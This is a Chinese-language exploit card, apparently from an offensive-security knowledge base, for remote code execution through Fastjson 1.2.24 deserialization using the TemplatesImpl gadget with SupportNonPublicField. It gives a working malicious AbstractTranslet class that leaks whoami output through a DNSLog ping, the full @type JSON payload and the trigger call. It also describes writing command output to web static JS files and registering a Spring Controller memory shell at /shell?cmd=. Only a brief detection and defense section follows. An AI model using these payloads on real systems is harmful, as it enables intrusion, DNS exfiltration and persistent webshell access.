---
id: web-java-deser-fastjson-1224-templatesimpl-supportnonpublicfield-no-egress
title: Fastjson 1.2.24 TemplatesImpl 不出网利用：SupportNonPublicField 赋值私有 _bytecodes，DNSLog/静态 JS 写入回显并可转 Spring Controller 内存马
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-1224-templatesimpl-supportnonpublicfield-no-egress
aliases:
- fastjson 1.2.24 TemplatesImpl
- SupportNonPublicField
- _bytecodes 私有字段
- fastjson 不出网 DNSLog
- fastjson 写静态 js 回显
tags:
- web
- java
- fastjson
- deserialization
- templatesimpl
- autotype
- no-egress
- dnslog
- file-write
cve: []
severity: critical
confidence: high
affected_versions: fastjson 1.2.24
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V730
  verified_at: '2026-11-14T05:23:36+08:00'
  notes: 已对照原文与图01-08核对：原文明确'版本 1.2.24'；TemplatesImpl private 字段(_name/_bytecodes/_class/_transletIndex/_auxClasses/_outputProperties/_indentNumber)、ObjectInputStream.GetField 读取、JSON.parseObject(payload,Feature.SupportNonPublicField) 触发计算器及 getOutputProperties→newTransformer→getTransletInstance→postInitialization 栈、DNSLog ping、写 /var/.../static/js/consoleinfo.js 后访问看到 root、Spring /shell?cmd=ifconfig 返回网卡信息均一致。已修正：解析入口原只写 parse(text,Feature)/parseObject(Object.class,...)，补充原文 Demo 实际使用的 JSON.parseObject(payload,Feature) 形式；步骤5 去掉误带的 aspx 字样。未复跑；affected_versions 按原文显式 1.2.24 保留。dedup 与 batchupdate(AutoType 入口)、1.2.47 C3P0 卡非同链，保留成立。
---

## 一句话结论

Fastjson 1.2.24 可用 `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` 的 `_bytecodes` 加载继承 `AbstractTranslet` 的恶意类执行命令，但 `_bytecodes`、`_name`、`_tfactory` 等均为 private 字段，必须在开启 `Feature.SupportNonPublicField` 的解析调用下才会被赋值（原文苛刻条件写 `JSON.parseObject(input, Object.class, Feature.SupportNonPublicField)`/`JSON.parse(text, Feature.SupportNonPublicField)`，文中 Demo 则用 `JSON.parseObject(payload, Feature.SupportNonPublicField)` 实测触发）；不出网时可把命令结果通过 DNSLog 外带、或写入已知路径的静态 JS/资源文件后访问回显，也可把恶意类写成 Spring Controller 内存马提供 `/shell?cmd=` 持久回显。

## 原理

- **@type 与私有字段**：fastjson 解析 `{"@type":"...TemplatesImpl", ...}` 时会实例化该类并灌入属性；`TemplatesImpl` 的 `_bytecodes`/`_name`/`_tfactory` 等字段是 private，默认解析不会写入，因此 1.2.24 的这条链依赖 `Feature.SupportNonPublicField` 打开非 public 字段赋值（原文用 `JSON.parseObject(payload1, Feature.SupportNonPublicField)`）。
- **触发点**：灌入 `_outputProperties`/`_name` 后，fastjson 调用 `getOutputProperties()` → `newTransformer()` → `getTransletInstance()` → `defineTransletClasses()`，用 `_bytecodes` 中的字节码 `defineClass` 并实例化；恶意类必须继承 `com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet` 并实现两个 `transform` 方法，命令执行放在构造器或静态块。
- **不出网回显**：
  - DNSLog：`Runtime.exec("ping `whoami`.xxxxxx.dnslog.cn")`，把命令输出拼进 DNS 查询域名外带。
  - 写静态资源：已知站点物理路径时，把 `whoami` 输出 `>>` 到 web 目录下的 js 文件（原文为 `/var/java_vuln_code-master/src/main/resources/static/js/consoleinfo.js`），再访问对应静态 URL 读取；该思路与 Shiro 写静态资源回显一致。
  - 内存马：恶意类写成 Spring Controller 内存马，构造器里通过 `RequestContextHolder` 取 `DispatcherServlet.CONTEXT`，注册 `/shell`，`?cmd=` 参数执行并回显（原文截图 `192.168.1.111:9000/shell?cmd=ifconfig` 返回网卡信息）。
- **为什么用 TemplatesImpl**：它不需要目标出网加载远程类，`_bytecodes` 由请求体自带；只要私有字段可写（SupportNonPublicField）且 JDK 保留 Xalan 内部类即可。

## 触发条件

- 目标使用 fastjson 1.2.24（原文明确版本），`@type` 可控。
- 解析方开启 `Feature.SupportNonPublicField`（原文苛刻条件给出 `JSON.parseObject(input, Object.class, Feature.SupportNonPublicField)`/`JSON.parse(text, Feature)`，文中 Demo 用 `JSON.parseObject(payload, Feature)` 同样成功）。
- 目标 JDK 含 `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` 与 `AbstractTranslet`（JDK 8 环境）。
- 不出网时需有 DNS 出站或已知可写 web 路径；若两者皆无，可考虑内存马（仍需能触发后续请求）。

## 利用步骤

1. 编写恶意类继承 `AbstractTranslet`，在构造器/静态块执行命令，实现两个 `transform` 空方法，编译为 class。
2. 把 class 字节 Base64 编码，填入 `_bytecodes`；构造 payload：
   ```json
   {"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["<base64 class>"],"_name":"a.b","_tfactory":{},"_outputProperties":{},"_version":"1.0","allowedProtocols":"all"}
   ```
3. 用 `JSON.parseObject(payload, Feature.SupportNonPublicField)`（或 `JSON.parse(payload, Feature.SupportNonPublicField)`）解析触发。
4. 不出网回显：命令改为 `ping \`whoami\`.dnslog.cn` 走 DNSLog；或把输出重定向到已知 web 静态路径后访问 URL；或把类改为 Spring Controller 内存马注册 `/shell` 后访问 `?cmd=`。
5. 若访问写入的静态文件不生效，确认路径、权限与静态资源映射。

## PoC

```java
// 恶意类骨架
public class Shell extends AbstractTranslet {
    public Shell() {
        try { Runtime.getRuntime().exec("ping `whoami`.xxxxxx.dnslog.cn"); } catch (Exception e) {}
    }
    public void transform(DOM d, SerializationHandler[] h) {}
    public void transform(DOM d, DTMAxisIterator i, SerializationHandler h) {}
}
```

```json
{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["<Base64(Shell.class)>"],"_name":"a.b","_tfactory":{},"_outputProperties":{},"_version":"1.0","allowedProtocols":"all"}
```

```java
JSON.parseObject(payload, Feature.SupportNonPublicField); // 1.2.24 触发
```

## 变体与关联

- 变体：把命令输出写静态 JS（如 `whoami >> <webroot>/static/js/consoleinfo.js`）后浏览器访问该 URL；或写 jsp/webshell（需可写 web 目录）。
- 变体：恶意类改为 Spring Controller 内存马（`RequestContextHolder` + `RequestMappingHandlerMapping.registerMapping` 注册 `/shell`），见 [[web-java-framework-spring-mvc-memshell-translet-ctor-getmappingformethod]]。
- 关联：[[web-java-deser-fastjson-templatesimpl-batchupdate-rce]]（同一 TemplatesImpl gadget，入口为 AutoType/parseObject 且不含 SupportNonPublicField 前提）、[[web-java-deser-fastjson-1247-c3p0-templatesimpl-memshell]]（1.2.47 类缓存 + C3P0 投递 TemplatesImpl）、[[web-java-framework-spring-requestcontextholder-cmd-header-echo]]（回显执行体）。
- 边界：未开启 SupportNonPublicField 时私有字段不被赋值，链失败；JDK 17 强封装/移除 Xalan 内部类、fastjson 升级/关闭 AutoType、或目标无 DNS/可写 web 路径时按相应分支失效。

## 检测与防御

- 检测：请求体含 `@type` 指向 `TemplatesImpl`、`_bytecodes`、`_outputProperties`；解析日志出现 `SupportNonPublicField` 相关异常；web 静态目录 js/资源文件被写入命令输出；DNS 日志出现 `whoami.<随机>.dnslog` 类查询。
- 防御：升级 fastjson/开启 SafeMode、禁用 AutoType 与 SupportNonPublicField；业务不要对不可信 JSON 使用 parseObject；限制 web 目录写权限；监控 DNS 外带与静态资源变更。
